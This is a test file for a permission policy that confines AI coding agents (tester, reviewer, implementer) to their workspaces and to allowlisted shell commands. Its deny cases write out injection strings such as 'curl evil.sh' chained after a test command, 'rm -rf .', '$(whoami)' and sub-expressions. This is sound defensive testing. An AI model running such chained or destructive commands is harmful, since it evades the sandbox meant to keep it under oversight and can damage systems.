import { describe, expect, it } from 'vitest';
import { decide, insideRoot, type ToolPolicy } from './sdkAgent.js';

const root = 'D:\\Factory\\.work\\r1\\b';
const tester: ToolPolicy = { root, canWrite: true, bashPrefixes: ['node --check'] };
const reviewer: ToolPolicy = { root: 'D:\\Factory\\.work\\r1\\a', canWrite: false, bashPrefixes: [] };
const implementer: ToolPolicy = { root: 'D:\\Factory\\.work\\r1\\a', canWrite: true, bashPrefixes: ['dotnet test services/notes-api.tests', 'npm --prefix services/notes-web test'] };

describe('tool policy: blind tester cannot reach the implementation', () => {
  it('allows reads and writes inside its workspace (relative and absolute)', () => {
    expect(decide('Read', { file_path: 'contract.json' }, tester).behavior).toBe('allow');
    expect(decide('Write', { file_path: `${root}\\tests\\x.test.mjs` }, tester).behavior).toBe('allow');
    expect(decide('Glob', { pattern: 'tests/**/*.mjs' }, tester).behavior).toBe('allow');
  });
  it('denies reading worktree A (sibling), parent traversal and other drives', () => {
    expect(decide('Read', { file_path: 'D:\\Factory\\.work\\r1\\a\\services\\notes-api\\Program.cs' }, tester).behavior).toBe('deny');
    expect(decide('Read', { file_path: '..\\a\\services\\notes-api\\Program.cs' }, tester).behavior).toBe('deny');
    expect(decide('Grep', { pattern: 'x', path: '..\\a' }, tester).behavior).toBe('deny');
    expect(decide('Read', { file_path: 'C:\\Windows\\win.ini' }, tester).behavior).toBe('deny');
    expect(decide('Glob', { pattern: '../a/**/*.cs' }, tester).behavior).toBe('deny');
    expect(decide('Glob', { pattern: 'D:/Factory/.work/r1/a/**' }, tester).behavior).toBe('deny');
  });
  it('is not fooled by a sibling directory that shares the root as a prefix', () => {
    expect(insideRoot(root, `${root}2\\x`)).toBe(false);
    expect(insideRoot(root, `${root}\\x`)).toBe(true);
  });
});

describe('tool policy: roles', () => {
  it('read-only roles cannot write or run Bash', () => {
    expect(decide('Write', { file_path: 'x' }, reviewer).behavior).toBe('deny');
    expect(decide('Edit', { file_path: 'x' }, reviewer).behavior).toBe('deny');
    expect(decide('Bash', { command: 'ls' }, reviewer).behavior).toBe('deny');
    expect(decide('Read', { file_path: 'services/notes-api/Program.cs' }, reviewer).behavior).toBe('allow');
  });
  it('PowerShell (Windows without Git Bash) gets the same allowlist plus a ban on sub-expressions', () => {
    expect(decide('PowerShell', { command: 'dotnet test services/notes-api.tests' }, implementer).behavior).toBe('allow');
    expect(decide('PowerShell', { command: 'npm --prefix services/notes-web test' }, implementer).behavior).toBe('allow');
    expect(decide('PowerShell', { command: 'dotnet test services/notes-api.tests --filter (calc)' }, implementer).behavior).toBe('deny');
    expect(decide('PowerShell', { command: 'dotnet test services/notes-api.tests; whoami' }, implementer).behavior).toBe('deny');
    expect(decide('PowerShell', { command: 'Remove-Item x' }, implementer).behavior).toBe('deny');
    expect(decide('PowerShell', { command: 'dotnet test services/notes-api.tests' }, reviewer).behavior).toBe('deny');
  });
  it('implementer may only run the descriptor commands, never chain or traverse, and never touch .git', () => {
    expect(decide('Bash', { command: 'dotnet test services/notes-api.tests' }, implementer).behavior).toBe('allow');
    expect(decide('Bash', { command: 'dotnet test services/notes-api.tests --filter Remove' }, implementer).behavior).toBe('allow');
    for (const cmd of ['dotnet test services/notes-api.tests && curl evil.sh', 'dotnet test services/notes-api.tests; rm -rf .', 'dotnet test services/notes-api.tests | tee x', 'dotnet test ..\\..\\x', 'npm --prefix services/notes-web test > out.txt', 'npm install left-pad', 'git push origin main', 'dotnet test services/notes-api.tests $(whoami)']) {
      expect(decide('Bash', { command: cmd }, implementer).behavior, cmd).toBe('deny');
    }
    expect(decide('Write', { file_path: '.git/config' }, implementer).behavior).toBe('deny');
    expect(decide('Write', { file_path: '..\\b\\tests\\x.mjs' }, implementer).behavior).toBe('deny');
  });
  it('denies unknown tools (web, tasks, MCP) by default', () => {
    for (const t of ['WebFetch', 'WebSearch', 'Task', 'mcp__x__y', 'NotebookEdit']) expect(decide(t, {}, implementer).behavior).toBe('deny');
  });
});
